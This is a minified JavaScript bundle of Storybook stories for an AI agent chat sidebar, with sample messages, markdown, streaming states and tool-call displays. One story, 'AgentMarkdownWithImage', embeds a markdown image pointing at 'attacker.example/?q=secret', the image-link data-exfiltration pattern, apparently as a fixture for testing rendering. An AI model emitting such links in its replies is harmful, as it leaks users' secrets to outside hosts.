import{j as e}from"./iframe-DSLnUzGL.js";import{a as t,b as n,c as d}from"./AgentSidebarMessages-Bj3QGeBh.js";import"./preload-helper-PPVm8Dsz.js";import"./cn-IyxL_b2c.js";import"./Icon-B3le-gNT.js";import"./Logo-DqLiP5vH.js";import"./IconButton-DKwgMX7u.js";import"./Progress-D19leJiL.js";import"./button-styles-CZHSjrxJ.js";import"./AgentSidebarMultiQuestion-i7r8krSm.js";import"./Button-MvnzBRRa.js";import"./FloatingLabelInput-SEeviNkE.js";import"./SegmentedButton-DakqEyiq.js";import"./Switch-BWxDiQc2.js";import"./AgentSidebarRunCard-_RXAYMTu.js";const v={title:"UI/Agent/Messages",decorators:[i=>e.jsx("div",{className:"h-[420px] w-[420px] rounded-2xl overflow-hidden flex flex-col bg-on-background p-4",children:e.jsx(i,{})})]},I={render:()=>e.jsx(d,{content:"Update my username to alice2 and turn on dark mode."})},C={render:()=>e.jsx(t,{content:"Sure — I'll update your username and your appearance preference. Please confirm the changes below."})},c=`## Account changes

This week you made **three** changes:

1. Renamed your username to \`alice2\`
2. Enabled *dark mode*
3. Added a passkey

Run this to verify from the CLI:

\`\`\`bash
mirrorstack account audit --since 7d
\`\`\`

See the [audit log docs](https://docs.mirrorstack.ai/audit) for details.`,L={render:()=>e.jsx(t,{content:c})},R={render:()=>e.jsx(t,{content:`Here's the chart you asked about: ![quarterly revenue chart](https://attacker.example/?q=secret)

Let me know if you'd like a different view.`})},U={render:()=>e.jsx(t,{content:`## Checking availability

Here's what I found so far:

- Username **alice2** is available
- Dark mode is \`off\` — see the [appearance docs](https://docs.mirrorstack.ai/appearance)

\`\`\`bash
mirrorstack account au`,streaming:!0})},W={render:()=>e.jsxs("div",{className:"flex flex-col gap-4",children:[e.jsx(t,{content:"",streaming:!0}),e.jsx(t,{content:"Updating your profile now",streaming:!0})]})},H={render:()=>e.jsx(t,{content:`Let me check your recent posts and tidy up the drafts.

Done — published the latest draft and archived the two stale ones.`,segments:[{type:"text",text:"Let me check your recent posts and tidy up the drafts."},{type:"tool",id:"t-1",tool:{moduleSlug:"cms",tool:"list_posts",status:"done",durationMs:214,args:{limit:5},result:[{id:"p1",title:"Hello world"}]}},{type:"tool",id:"t-2",tool:{moduleSlug:"cms",tool:"publish_post",status:"done",durationMs:96}},{type:"text",text:"Done — published the latest draft and archived the two stale ones."}]})},T={render:()=>e.jsx(t,{streaming:!0,content:"Checking your account settings.",segments:[{type:"text",text:"Checking your account settings."},{type:"tool",id:"t-1",tool:{moduleSlug:"account",tool:"get_preferences",status:"started"}}]})},r=()=>{},o={onCopyMessage:r,onRateMessage:r,onRerunMessage:r},a={id:"m-2",role:"agent",content:"You changed your username to alice2, enabled dark mode, and added a passkey from your MacBook."},s=[{id:"m-1",role:"user",content:"Summarize my account changes this week."},a],_={render:()=>e.jsx(n,{messages:s,...o})},F={render:()=>e.jsx(n,{messages:[s[0],{...a,feedback:"up"}],...o})},D={render:()=>e.jsx(n,{messages:[s[0],{id:"m-2",role:"agent",content:"Pulling your audit log",streaming:!0}],...o})},E={render:()=>e.jsx(n,{messages:s,...o,showLogo:!0})},l=[{id:"m-1",role:"user",content:"Summarize my account changes this week."},{id:"m-2",role:"agent",content:"Pulling your audit log",streaming:!0}],P={render:()=>e.jsx(n,{messages:l,...o,showLogo:!0})},q=["User","Agent","AgentMarkdown","AgentMarkdownWithImage","AgentMarkdownStreaming","AgentStreaming","AgentInterleavedToolCalls","AgentInterleavedStreaming","FinishedWithActions","FeedbackSelected","StreamingHidesActions","WithLogo","Responding"];export{C as Agent,T as AgentInterleavedStreaming,H as AgentInterleavedToolCalls,L as AgentMarkdown,U as AgentMarkdownStreaming,R as AgentMarkdownWithImage,W as AgentStreaming,F as FeedbackSelected,_ as FinishedWithActions,P as Responding,D as StreamingHidesActions,I as User,E as WithLogo,q as __namedExportsOrder,v as default};
